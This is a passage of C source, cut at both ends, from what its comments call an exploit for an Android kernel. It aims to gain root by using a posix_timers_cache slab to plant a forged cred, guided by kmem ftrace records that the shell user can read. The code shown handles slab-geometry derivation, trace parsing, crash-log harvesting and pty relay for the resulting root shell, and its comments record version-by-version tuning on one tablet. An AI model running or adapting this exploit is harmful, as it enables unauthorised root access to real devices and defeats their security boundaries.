 * fd 9 and the parent relays master <-> terminal.  The child's stdout no
 * longer has to be inherited correctly for its output to be seen. */
static int g_pty_master = -1;
static int g_pty_slave = -1;
static int g_use_pty;
static int g_stdout_is_tty;
/* v17: the exploit log stops writing to stdout once the root shell owns
 * the terminal, so the user sees the shell and nothing else. */
static int g_log_stdout = 1;
/*
 * v16: the trace scratch is mmap'd, not malloc'd, so the pages (and
 * their swap entries) can be handed back to the kernel with one
 * SIGUSR1.  The freezer helper sends it after the shell is up.
 */
static void *g_scratch;
static size_t g_scratch_len;
static _Atomic int g_scratch_released;

static void release_scratch(int sig)
{
    (void)sig;
    if (g_scratch && atomic_exchange(&g_scratch_released, 1) == 0)
    {
        munmap(g_scratch, g_scratch_len);
        g_scratch = NULL;
    }
}
static unsigned g_t_page_alloc, g_t_page_free;

static void logf(const char *fmt, ...);

static int pty_open(int *mp, int *sp)
{
    int m = -1, s = -1;
    char name[128];
    char *nm;

    m = posix_openpt(O_RDWR | O_NOCTTY);
    if (m < 0)
    {
        m = open("/dev/ptmx", O_RDWR | O_NOCTTY);
        if (m < 0)
            return -1;
    }
    (void)grantpt(m);
    (void)unlockpt(m);
    nm = ptsname(m);
    if (!nm)
        return -1;
    snprintf(name, sizeof(name), "%s", nm);
    s = open(name, O_RDWR | O_NOCTTY);
    if (s < 0)
        return -1;
    {
        struct winsize ws;

        memset(&ws, 0, sizeof(ws));
        ws.ws_row = 40;
        ws.ws_col = 120;
        (void)ioctl(m, TIOCSWINSZ, &ws);
    }
    /*
     * v17: when the parent's stdin is not a tty (a plain 'adb shell cmd'),
     * the terminal that echoes the user's keystrokes is the one on the
     * phone.  The pty slave would echo them a second time, so keep the
     * pty quiet and let the phone's terminal do the echoing.
     */
    if (!isatty(STDIN_FILENO))
    {
        struct termios tio;

        if (tcgetattr(m, &tio) == 0)
        {
            tio.c_lflag &= ~(tcflag_t)ECHO;
            (void)tcsetattr(m, TCSANOW, &tio);
        }
    }
    *mp = m;
    *sp = s;
    return 0;
}

static ssize_t read_full(int fd, void *buf, size_t n)
{
    size_t got = 0;

    while (got < n)
    {
        ssize_t r = read(fd, (char *)buf + got, n - got);

        if (r > 0)
        {
            got += (size_t)r;
            continue;
        }
        if (r == 0)
            break;
        if (errno == EINTR)
            continue;
        return -1;
    }
    return (ssize_t)got;
}

/* Android has no /bin/sh, so popen()/system() cannot be used here. */
static int run_sh(const char *cmd, char *out, size_t outlen)
{
    int pfd[2];
    pid_t p;
    size_t got = 0;

    if (!out || outlen == 0)
        return -1;
    out[0] = 0;
    if (pipe(pfd) != 0)
        return -1;
    p = fork();
    if (p < 0)
    {
        close(pfd[0]);
        close(pfd[1]);
        return -1;
    }
    if (p == 0)
    {
        close(pfd[0]);
        dup2(pfd[1], 1);
        dup2(pfd[1], 2);
        if (pfd[1] > 2)
            close(pfd[1]);
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }
    close(pfd[1]);
    while (got + 1 < outlen)
    {
        ssize_t r = read(pfd[0], out + got, outlen - got - 1);

        if (r > 0)
            got += (size_t)r;
        else if (r == 0)
            break;
        else if (errno == EINTR)
            continue;
        else
            break;
    }
    out[got] = 0;
    close(pfd[0]);
    waitpid(p, NULL, 0);
    return (int)got;
}

/*
 * v26: the kernel's own words are the only evidence that survives a
 * panic.  dmesg is not readable from the shell domain on this build, but
 * the shell user is in the log group, so the kernel ring buffer comes
 * out of logcat.  Capture it whenever the run ends in a way that looks
 * like a crash - the message names the guilty function.
 */
static void log_sync_now(void);

static void log_kernel_tail(const char *tag)
{
    char out[8192];
    int n;
    size_t off = 0;

    n = run_sh("logcat -b kernel -d 2>/dev/null | tail -100", out,
               sizeof(out));
    if (n <= 0)
    {
        n = run_sh("dmesg 2>/dev/null | tail -60", out, sizeof(out));
        if (n <= 0)
            return;
        tag = "kmsg";
    }
    while (off < (size_t)n)
    {
        char chunk[900];
        size_t k = (size_t)n - off;

        if (k > sizeof(chunk) - 1)
            k = sizeof(chunk) - 1;
        memcpy(chunk, out + off, k);
        chunk[k] = 0;
        logf("[%s] %s", tag, chunk);
        off += k;
    }
    log_sync_now();
}

/*
 * v27: harvest the previous boot's crash evidence.
 *
 * A panic reboots the tablet, and the reboot wipes the kernel ring
 * buffer - by the time anyone can look, the message that named the
 * guilty function is gone.  logcat -b kernel is not readable from the
 * shell domain on this build either.
 *
 * The one place the previous boot's panic survives is pstore (ramoops):
 * the kernel writes the panic text into persistent RAM and the next
 * boot exposes it under /sys/fs/pstore/.  The log file in
 * /data/local/tmp survives the reboot too, so dumping pstore at the
 * start of the NEXT run puts the previous panic right into that log.
 */
static void log_shell_out(const char *tag, const char *cmd)
{
    char out[8192];
    int n;
    size_t off = 0;

    n = run_sh(cmd, out, sizeof(out));
    if (n <= 0)
        return;
    while (off < (size_t)n)
    {
        char chunk[900];
        size_t k = (size_t)n - off;

        if (k > sizeof(chunk) - 1)
            k = sizeof(chunk) - 1;
        memcpy(chunk, out + off, k);
        chunk[k] = 0;
        logf("[%s] %s", tag, chunk);
        off += k;
    }
    log_sync_now();
}

static void harvest_previous_crash(void)
{
    log_shell_out("pstore",
                  "for f in /sys/fs/pstore/*; do echo \"== $f ==\"; "
                  "cat $f 2>&1; done 2>/dev/null | tail -90");
    log_shell_out("lastkmsg", "cat /proc/last_kmsg 2>&1 | tail -60");
    log_shell_out("kmsg", "dmesg 2>&1 | tail -60");
    log_shell_out("logcatk", "logcat -b kernel -d 2>&1 | tail -60");
}

static void dump_file(const char *path)
{
    char buf[2048];
    int fd, n;

    fd = open(path, O_RDONLY);
    if (fd < 0)
        return;
    n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return;
    buf[n] = 0;
    logf("--- %s ---\n%s--- end %s ---\n", path, buf, path);
}

static void slab_usage(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];

    if (!f)
        return;
    while (fgets(line, sizeof(line), f))
    {
        unsigned active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache", 18))
            continue;
        if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
            logf("[slab] %s active=%u total=%u\n", tag, active, total);
        break;
    }
    fclose(f);
}

/*
 * Read the *real* geometry of posix_timers_cache from /proc/slabinfo.
 *
 * This is the authoritative source when the shell can read it.  The
 * kernel normally creates slabinfo 0400; Android may relax it to 0440
 * root:log, but shell access also needs supplementary gid log and an
 * SELinux allow for proc_slabinfo.  Tracefs metadata is a separate,
 * commonly denied path.  The slabinfo columns are
 *   name active_objs num_objs objsize objperslab pagesperslab
 * so pagesperslab alone fixes the SLUB order, no voting required.
 *
 * Why this matters: calibrate_base()'s vote picks the order that makes the
 * recorded slab pages line up, and that vote can be wrong.  A phone with 31
 * objects per slab has order 1; if the vote returns order 0, SLAB_SIZE
 * becomes 4096 while the kernel is really grouping 31 objects into 8192
 * bytes.  Every offset derived from SLAB_MASK / SLAB_OFF_MASK is then wrong
 * (the fake cred lands half a slab away from the node, the spray sends 4096
 * where 8192 is needed), the plant "succeeds" and the child never changes
 * uid.  That is exactly the `mode=fake ... agree=0 ... child woke uid=2000`
 * failure: the trigger and the erase worked, the payload was in the wrong
 * place.
 *
 * Returns 0 and fills the out-params on success, -1 when slabinfo is
 * unreadable or the line does not parse.
 */
static int slabinfo_geometry(unsigned *out_order, unsigned long *out_size,
                             unsigned long *out_objsize,
                             unsigned long *out_objperslab)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];
    int r = -1;

    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f))
    {
        char name[64];
        unsigned long active = 0, total = 0, objsize = 0, objper = 0;
        unsigned long pages = 0;

        if (strncmp(line, "posix_timers_cache ", 19))
            continue;
        if (sscanf(line, "%63s %lu %lu %lu %lu %lu", name, &active, &total,
                   &objsize, &objper, &pages) != 6)
            break;
        if (!pages || pages > 32)
            break;
        /* pagesperslab is a power of two; the exponent is the SLUB order. */
        {
            unsigned order = 0;

            while ((1UL << order) < pages)
                order++;
            if ((1UL << order) != pages)
                break;
            *out_order = order;
            *out_size = (unsigned long)getpagesize() << order;
            *out_objsize = objsize;
            *out_objperslab = objper;
            r = 0;
        }
        break;
    }
    fclose(f);
    return r;
}

/*
 * Free objects currently parked in posix_timers_cache, i.e. how many
 * timer_create() calls this boot can serve without asking SLUB for a new
 * slab.  Calibration needs that number: see calibrate_base().
 */
static long slab_free_objects(void)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];
    long r = -1;

    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f))
    {
        unsigned long active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache ", 19))
            continue;
        if (sscanf(line, "posix_timers_cache %lu %lu", &active, &total) == 2 &&
            total >= active)
            r = (long)(total - active);
        break;
    }
    fclose(f);
    return r;
}

/*
 * Derive posix_timers_cache's SLUB order from timer allocation addresses
 * alone, for the case where /proc/slabinfo is unreadable (the kernel creates
 * it 0400 and Android may not relax the DAC mode for shell).  No root is
 * involved either way: this uses only
 * the shell-domain trace records the exploit already reads.
 *
 * The lowest set bit of a slab address is NOT the order: SLUB keeps the
 * block's `struct slab` at the start of the first page, so objects begin
 * after it and `ptr & -ptr` is a lower bound on the block size, never an
 * upper one -- on the device that reported this bug it yields 0x1000 for a
 * block that is really 0x2000.
 *
 * The reliable signal is the in-slab period.  Objects sit at
 * page ->+#+0, +1*obj, +2*obj, ... with the same offset inside every page of
 * the block, so an 8K slab with 31 objects leaves a cluster of this slab's
 * addresses inside each 8K window (15 or 16 per 4K half), and an order-0
 * slab shows the same periodicity inside 4K.  Score each candidate order by
 * how many addresses are object-aligned within it.
 */
static unsigned derive_order_from_ptrs(const unsigned long long *ptrs,
                                       int nrec, unsigned long long objsize)
{
    unsigned best_order = 0;
    int best_score = -1;

    if (!nrec || !objsize || objsize > ((unsigned long long)getpagesize() << 3))
        return 0;

    for (unsigned order = 0; order <= 3; order++)
    {
        unsigned long long size = (unsigned long long)getpagesize() << order;
        unsigned long long per = size / objsize;
        int aligned = 0;

        if (!per || per > 1024)
            continue;
        for (int i = 0; i < nrec; i++)
            if (((ptrs[i] & (size - 1)) % objsize) == 0)
                aligned++;
        /*
         * Require near-total alignment: a 4K window on an 8K slab aligns
         * only about half the addresses.  Prefer the largest order that
         * qualifies, because an 8K block also satisfies the 4K test.
         */
        if (aligned * 20 >= nrec * 19 && aligned > best_score)
        {
            best_score = aligned;
            best_order = order;
        }
    }
    return best_order;
}

/* posix_timers_cache active object count, or -1 when unreadable. */
static long slab_active(void)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];
    long r = -1;

    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f))
    {
        if (!strncmp(line, "posix_timers_cache", 18))
        {
            unsigned active = 0, total = 0;

            if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
                r = (long)active;
            break;
        }
    }
    fclose(f);
    return r;
}

/*
 * Every line is also appended to /data/local/tmp/timer_last.log and fsynced,
 * so a kernel panic cannot destroy the evidence of which mode/payload ran.
 *
 * The file belongs to one exploit run: a top-level invocation truncates it
 * when it opens the log.  The helper stages the trigger re-execs (argv[0]=""
 * and the "wait" child) are part of the same run, so they append instead;
 * otherwise the re-exec would erase the evidence right before the race.
 */
static int g_logfd = -1;
/*
 * v25: stdout and the log file can be the same file.  When the
 * program is run with its output redirected into the log, logf()
 * writes every line twice: once at the shared stdout offset and
 * once at the end of the file (the log fd is O_APPEND).  The two
 * streams overwrite each other and whole lines disappear - that is
 * where the parent's lines went missing in the v24 kern run.
 */
static int g_log_is_stdout;

/*
 * v24: sync every log line while the risky stage runs.  v21 did that as
 * well and the reboot was blamed on it, but the reboot turned out to be
 * the planted cred, not the sync.  Losing the evidence is now the bigger
 * risk: v23's kern run rebooted the tablet and the log came back with
 * the previous run's content.
 */
static int g_fsync_each;
/*
 * v26: in the fake-cred phase the child must not touch the filesystem
 * between the cred swap and the fork.  Every path that opens a file runs
 * a SELinux check against the forged cred, and the whole point of the
 * forged blob is that we do not want the kernel to look at it.  The step
 * note goes to the log descriptor the parent opened before the swap
 * instead; that descriptor was permission checked long before.
 */
static int g_note_log_only;

static void log_open(int argc, char **argv)
{
    int nested = (argc > 0 && argv[0] && argv[0][0] == '\0')
                 || (argc > 1 && !strcmp(argv[1], "wait"));
    int flags = O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC;

    /*
     * v24: never truncate.
     *
     * v23's kern run crashed the tablet and the log file came back with
     * the PREVIOUS run's content: the truncate and everything written
     * after it were still in the page cache when the tablet went down,
     * so the crash took the whole kern run with it.  Appending keeps
     * every earlier run readable, and the separator below tells the runs
     * apart.
     */
    g_logfd = open("/data/local/tmp/timer_last.log", flags, 0644);
    if (g_logfd >= 0)
    {
        struct stat sa, sb;

        if (!fstat(STDOUT_FILENO, &sa) && !fstat(g_logfd, &sb) &&
            sa.st_dev == sb.st_dev && sa.st_ino == sb.st_ino)
            g_log_is_stdout = 1;
    }
    if (!nested && g_logfd >= 0)
    {
        char sep[192];
        int n = snprintf(sep, sizeof(sep),
                         "=== RUN %s pid=%d %s ===\n",
                         (argc > 0 && argv[0]) ? argv[0] : "?",
                         (int)getpid(),
                         (argc > 1 && argv[1]) ? argv[1] : "");
        (void)write(g_logfd, sep, (size_t)n);
        (void)fsync(g_logfd);
    }
}

/*
 * v21: the capability data the child reports, in the kernel's own layout
 * (include/uapi/linux/capability.h).  6.1 and the device's BTF agree on it.
 */
struct v21_cap_hdr {
    unsigned int version;
    unsigned int pid;
};

/*
 * v23: the real userspace layout.  kernel/capability.c:sys_capget fills
 * two entries of three u32: entry 0 carries the low 32 bits of
 * effective/permitted/inheritable, entry 1 the high 32 bits.  v22 read
 * the 24 bytes as one flat block and mixed the fields up, so every
 * number it printed was meaningless.
 */
struct v23_cap_data {
    unsigned int effective;
    unsigned int permitted;
    unsigned int inheritable;
};

static void logf(const char *fmt, ...)
{
    char buf[1024];
    va_list ap;
    int n;

    va_start(ap, fmt);
    n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n <= 0)
        return;
    if (n > (int)sizeof(buf) - 1)
        n = (int)sizeof(buf) - 1;
    if (g_logfd >= 0)
    {
        /*
         * fsync on every line is expensive on f2fs, and a stalled
         * fsync would hang the whole run.  The file write is what
         * survives a panic, so keep it, but do not sync every line.
         */
        struct timespec ts;
        static long long last_sync;
        long long now_ms_v;

        (void)write(g_logfd, buf, (size_t)n);
        /*
         * v22: back to the throttled sync that v19 and v20 proved safe on
         * this tablet.  v21 synced every single line and the device
         * rebooted instantly without even leaving a log file behind - the
         * per line sync was the only thing v21 changed on the path that
         * run died on.  The sync itself is not the problem (v19 and v20
         * fsynced this same file every 250 ms here without trouble), the
         * rate is: a sync in the middle of the calibration or the spray
         * is a stall in the middle of a race.  The lines that must not be
         * lost are synced explicitly with log_sync_now().
         */
        if (clock_gettime(CLOCK_MONOTONIC, &ts) == 0)
            now_ms_v = (long long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
        else
            now_ms_v = 0;
        if (g_fsync_each)
        {
            /*
             * v24: the kern stage syncs every line.  The logf() calls
             * inside the spray burst are few, so the sync rate stays
             * low, and every line that matters is on disk before the
             * next instruction can panic the kernel.
             */
            (void)fsync(g_logfd);
        }
        else if (now_ms_v - last_sync > 250)
        {
            last_sync = now_ms_v;
            (void)fsync(g_logfd);
        }
    }
    /*
     * v25: stdout comes last.  The log file is the evidence; the
     * terminal is only a mirror of it.  Writing the terminal
     * first meant a full pty buffer could block the write and
     * cost us the log line - which is what happened to the parent
     * in the v24 kern run.
     */
    if (g_log_stdout && !g_log_is_stdout)
        (void)write(STDOUT_FILENO, buf, (size_t)n);
}

/*
 * v22: the log has to survive a panic - but not by syncing every line.
 *
 * v21 synced every single line and the tablet rebooted instantly without
 * even leaving a log file behind.  The sync itself was never the problem
 * (v19 and v20 synced this same file every 250 ms on this tablet without
 * trouble), the rate was: a sync in the middle of the calibration or the
 * spray is a stall in the middle of a race.
 *
 * So v22 keeps the throttled sync and adds two explicit helpers:
 * log_sync_now() for the handful of lines that have to be on disk before
 * the next step, and log_durable() for the start of the run: it syncs the
 * file AND its directory entry, so "the log file exists" is a fact on
 * the disk even if the very next instruction panics the kernel.
 */
static void log_sync_now(void)
{
    if (g_logfd >= 0)
        (void)fsync(g_logfd);
}

static void log_durable(void)
{
    int dfd;

    if (g_logfd >= 0)
        (void)fsync(g_logfd);
    dfd = open("/data/local/tmp", O_RDONLY | O_DIRECTORY | O_CLOEXEC);
    if (dfd >= 0)
    {
        (void)fsync(dfd);
        close(dfd);
    }
}

/*
 * v19: descriptor accounting.
 *
 * v18 died three plants into the run with EMFILE and parked at "no spray
 * sockets".  Nothing ever counted the descriptors, so the leak was
 * invisible.  Count them, and log the limit next to the count.
 */
static int count_open_fds(void)
{
    DIR *d = opendir("/proc/self/fd");
    struct dirent *e;
    int n = 0;

    if (!d)
        return -1;
    while ((e = readdir(d)))
    {
        if (e->d_name[0] == '.')
            continue;
        n++;
    }
    closedir(d);
    return n > 0 ? n - 1 : 0;
}

static unsigned long long rlimit_nofile(void)
{
    struct rlimit rl;

    if (getrlimit(RLIMIT_NOFILE, &rl))
        return 0;
    return (unsigned long long)rl.rlim_cur;
}

/* Real uid as seen through /proc.  The zero plant writes cred->uid; reading
 * it back is the only way to know the stale rb_erase actually ran on the
 * payload, because a later reclaim of the same page can make run_plant()
 * report success even when the write happened before the payload was in
 * place. */
static int proc_uid(pid_t pid)
{
    char path[64], buf[512];
    int fd, n;
    char *p;

    snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    p = strstr(buf, "\nUid:");
    if (!p)
        return -1;
    p += 5;
    while (*p == ' ' || *p == '\t')
        p++;
    return atoi(p);
}

static int proc_uid_at(pid_t pid, int idx)
{
    char path[64], buf[512];
    int fd, n, i;
    char *p;

    snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    p = strstr(buf, "\nUid:");
    if (!p)
        return -1;
    p += 5;
    for (i = 0; i < idx; i++)
    {
        while (*p == ' ' || *p == '\t')
            p++;
        while (*p && *p != ' ' && *p != '\t' && *p != '\n')
            p++;
    }
    while (*p == ' ' || *p == '\t')
        p++;
    return atoi(p);
}

/*
 * v17: a snapshot of the memory the plant is about to move.  If the
 * device stalls again, these two lines say whether the spray was the
 * thing that filled the memory.
 */
static void log_mem_snapshot(const char *tag)
{
    char out[1024];

    slab_usage(tag);
    if (run_sh("grep -E 'MemFree:|Slab:|SReclaimable:' /proc/meminfo",
               out, sizeof(out)) > 0)
        logf("[mem:%s] %s", tag, out);
}

static void log_proc_ids(pid_t pid)
{
    char path[64], buf[1024];
    int fd, n;
    char *p;

    snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return;
    n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return;
    buf[n] = 0;
    p = strstr(buf, "\nUid:");
    if (!p)
        return;
    p++;
    logf("[+] child %s\n", p);
}

static void log_proc_read(pid_t pid, const char *name)
{
    char path[96], buf[2048];
    int fd, n;

    snprintf(path, sizeof(path), "/proc/%d/%s", (int)pid, name);
    fd = open(path, O_RDONLY);
    if (fd < 0)
    {
        logf("[!] %s: open failed\n", path);
        return;
    }
    n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
    {
        logf("[!] %s: read failed\n", path);
        return;
    }
    buf[n] = 0;
    logf("[+] %s: %s", path, buf);
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0)
        return -1;
    int r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}
static int pin(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    return sched_setaffinity(0, sizeof(set), &set);
}

/*
 * Pick the CPU the whole run traces on.
 *
 * Every capture reads one CPU's trace_pipe_raw, so the allocating process has
 * to be pinned to that same CPU.  If sched_setaffinity() fails, the
 * allocations happen elsewhere and read_cpu() returns a buffer they never
 * touched, which reads exactly like a wrong profile (`site=0 count=0`) while
 * the page-event discovery still succeeds from unrelated kernel activity.
 * Vendor cpusets can deny the shell domain the CPU a profile assumes, so fall
 * back to a CPU the mask actually allows instead of silently tracing the
 * wrong one.
 */
static int pin_trigger_cpu(int want)
{
    cpu_set_t set;

    if (!pin(want))
        return want;
    CPU_ZERO(&set);
    if (sched_getaffinity(0, sizeof(set), &set) || !CPU_COUNT(&set))
    {
        logf("[!] cannot pin to cpu %d (%s) and cannot read the allowed set; "
             "tracing cpu %d anyway\n", want, strerror(errno), want);
        return want;
    }
    for (int c = 0; c < CPU_SETSIZE; c++)
        if (CPU_ISSET(c, &set) && !pin(c))
        {
            logf("[!] cannot pin to cpu %d (%s); the allowed set has cpu %d, "
                 "tracing there instead\n", want, strerror(errno), c);
            return c;
        }
    logf("[!] cannot pin to cpu %d (%s); no allowed cpu accepted the "
         "affinity, tracing cpu %d anyway\n", want, strerror(errno), want);
    return want;
}
static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

static int rd_file(const char *path, char *buf, size_t cap)
{
    int fd = open(path, O_RDONLY);
    ssize_t r;

    if (fd < 0)
        return -1;
    r = read(fd, buf, cap - 1);
    close(fd);
    if (r < 0)
        return -1;
    buf[r] = 0;
    return (int)r;
}

/*
 * Enable the three kmem events the exploit reads.
 *
 * The rss_stat trigger is the documented single-write path, but a failed
 * write there is silent.  A run that ends up with the page events on and
 * kmem_cache_alloc off still discovers the page event ids and then reports
 * `site=0 count=0`, which is indistinguishable from a wrong timer_site.  Read
 * every event back and fall back to its own `enable` file, naming any event
 * that stays off.
 */
static void enable_events(void)
{
    static const char *evs[] = {
        "kmem_cache_alloc",
        "mm_page_free",
        "mm_page_alloc",
    };

    for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
    {
        char path[192], cmd[128], val[16];

        snprintf(cmd, sizeof(cmd), "enable_event:kmem:%s\n", evs[i]);
        wr(TR "/events/kmem/rss_stat/trigger", cmd);
        snprintf(path, sizeof(path), TR "/events/kmem/%s/enable", evs[i]);
        if (rd_file(path, val, sizeof(val)) > 0 && val[0] == '1')
            continue;
        wr(path, "1");
        if (rd_file(path, val, sizeof(val)) <= 0 || val[0] != '1')
            logf("[!] kmem:%s is not enabled (%s); captures that need it "
                 "will read nothing\n", evs[i], path);
    }
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
static void trace_start(void)
{
    /*
     * vivo port 2: give every CPU a bigger ring buffer.  The child execs
     * right after the fork and the parent reads the buffer only after the
     * child signalled readiness; with the default 8K buffer a busy system
     * can overwrite the cred record in between.  Best effort: a shell
     * domain that may not touch buffer_size_kb just keeps the default.
     */
    wr(TR "/buffer_size_kb", "4096");
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    drain_cpu(g_cpu);
    wr(TR "/tracing_on", "1");
}
static void trace_stop(void) { wr(TR "/tracing_on", "0"); }

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

static int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/*
 * Pair each timer slab with the page_alloc that created it.  The
 * trace stream is in time order, so the page_alloc immediately preceding a
 * slab's first object is that slab's page.  This yields the victim pfn
 * without depending on a voted linear-map base.
 */
static int pair_slab_pfn(const unsigned char *b, size_t n, int pid,
                         unsigned long long vslab,
                         unsigned long long *out_pfn)
{
    unsigned long long pend[64];
    int np = 0;

    for (size_t i = 8; i + 40 <= n; i += 4)
    {
        if ((int)u32(b, i - 4) != pid)
            continue;
        if ((u32(b, i - 8) & 0xffff) == g_t_page_alloc)
        {
            unsigned long long pfn = u64(b, i);

            if (pfn < (1ULL << 26) && u32(b, i + 8) == SLAB_ORDER)
            {
                if (np == 64)
                    memmove(pend, pend + 1, 63 * sizeof(pend[0])), np--;
                pend[np++] = pfn;
            }
            continue;
        }
        if ((u64(b, i) & 0x1fffffULL) != TIMER_SITE_LOW21 ||
            u64(b, i + ALLOC_REQ_OFF) != TIMER_ALLOC ||
            u64(b, i + ALLOC_REQ_OFF + 8) != TIMER_ALLOC)
            continue;
        {
            unsigned long long ptr = u64(b, i + 8);

            if (!is_kernel_ptr(ptr) || (ptr & SLAB_MASK) != vslab)
                continue;
            if (np > 0)
            {
                *out_pfn = pend[np - 1];
                return 1;
            }
            return 0;
        }
    }
    return 0;
}

/*
 * Raw ftrace field layout (per-boot ids have no readable metadata):
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   mm_page_alloc/free: [i-8] type, [i-4] pid, [i] pfn, [i+8] order
 */
static unsigned long long g_timer_site_rt;   /* runtime timer call site */
static unsigned long long g_cred_site_rt;    /* runtime cred call site  */

static int site_congruent(unsigned long long site, unsigned long long st);

static int scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site)
{
    enum { MAXS = 32 };
    unsigned long long sites[MAXS];
    int counts[MAXS], ns = 0;
    int cnt = 0;

    for (size_t i = 8; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr, rq, al;
        int k;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        if (g_timer_site_rt)
        {
            if (site != g_timer_site_rt)
                continue;
        }
        else if (!site_congruent(site, STATIC_TIMER_SITE))
            continue;
        ptr = u64(b, i + 8);
        rq = u64(b, i + ALLOC_REQ_OFF);
        al = u64(b, i + ALLOC_REQ_OFF + 8);
        /*
         * vivo port: the slab slot size is not always the struct size, so
         * the upstream "both fields must equal TIMER_ALLOC" test rejects
         * every record.  Accept a match on either field.
         */
        if ((rq != TIMER_ALLOC && al != TIMER_ALLOC) || !is_kernel_ptr(ptr))
            continue;
        for (k = 0; k < ns; k++)
            if (sites[k] == site)
            {
                counts[k]++;
                break;
            }
        if (k == ns && ns < MAXS)
        {
            sites[ns] = site;
            counts[ns] = 1;
            ns++;
        }
        if (cnt < max)
            out[cnt++] = ptr;
    }
    if (first_site)
    {
        if (g_timer_site_rt)
            *first_site = g_timer_site_rt;
        else if (ns)
        {
            int bi = 0;

            for (int k = 1; k < ns; k++)
                if (counts[k] > counts[bi])
                    bi = k;
            *first_site = sites[bi];
        }
    }
    return cnt;
}

/*
 * What a failed timer scan actually saw.
 *
 * scan_timer_allocs() rejects every record whose call_site low21 differs from
 * the profile.  That is the right call for the exploit itself, because the
 * same value is the slide anchor, but it leaves a device with the right slab
 * geometry and a different kernel text with nothing but `site=0 count=0`.
 * This second pass drops the site filter so the log can tell the three cases
 * apart: the event never recorded, the object size is different, or the
 * profile call site is wrong (and then which call sites the kernel did use).
 */
static void explain_timer_scan(const unsigned char *b, size_t n, int pid)
{
    enum { MAXK = 64 };
    unsigned long long key[MAXK];
    int cnt[MAXK];
    int nk = 0, total = 0, sized = 0;

    for (size_t i = 8; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        ptr = u64(b, i + 8);
        if (!is_kernel_ptr(site) || !is_kernel_ptr(ptr))
            continue;
        req = u64(b, i + ALLOC_REQ_OFF);
        alloc = u64(b, i + ALLOC_REQ_OFF + 8);
        if (!alloc || alloc < req)
            continue;
        total++;
        if (req != TIMER_ALLOC || alloc != TIMER_ALLOC)
            continue;
        sized++;
        for (int k = 0; k < nk; k++)
            if (key[k] == site)
            {
                cnt[k]++;
                goto next;
            }
        if (nk < MAXK)
        {
            key[nk] = site;
            cnt[nk] = 1;
            nk++;
        }
    next:;
    }

    if (!total)
    {
        logf("[-] the trace holds no kmem_cache_alloc record for pid %d; the "
             "kmem:kmem_cache_alloc event is not recording on this kernel\n",
             pid);
        return;
    }
    if (!sized)
    {
        logf("[-] %d kmem_cache_alloc records for pid %d, none with bytes_req "
             "== bytes_alloc == %#llx; posix_timers_cache has a different "
             "object size here than the profile\n", total, pid,
             (unsigned long long)TIMER_ALLOC);
        return;
    }
    logf("[-] %d of %d kmem_cache_alloc records are %#llx-byte slab "
         "allocations, but no call_site has low21 %#llx (conf timer_site="
         "%#llx)\n", sized, total, (unsigned long long)TIMER_ALLOC,
         TIMER_SITE_LOW21, STATIC_TIMER_SITE);
    for (int k = 0; k < nk && k < 4; k++)
    {
        int best = -1;

        for (int j = 0; j < nk; j++)
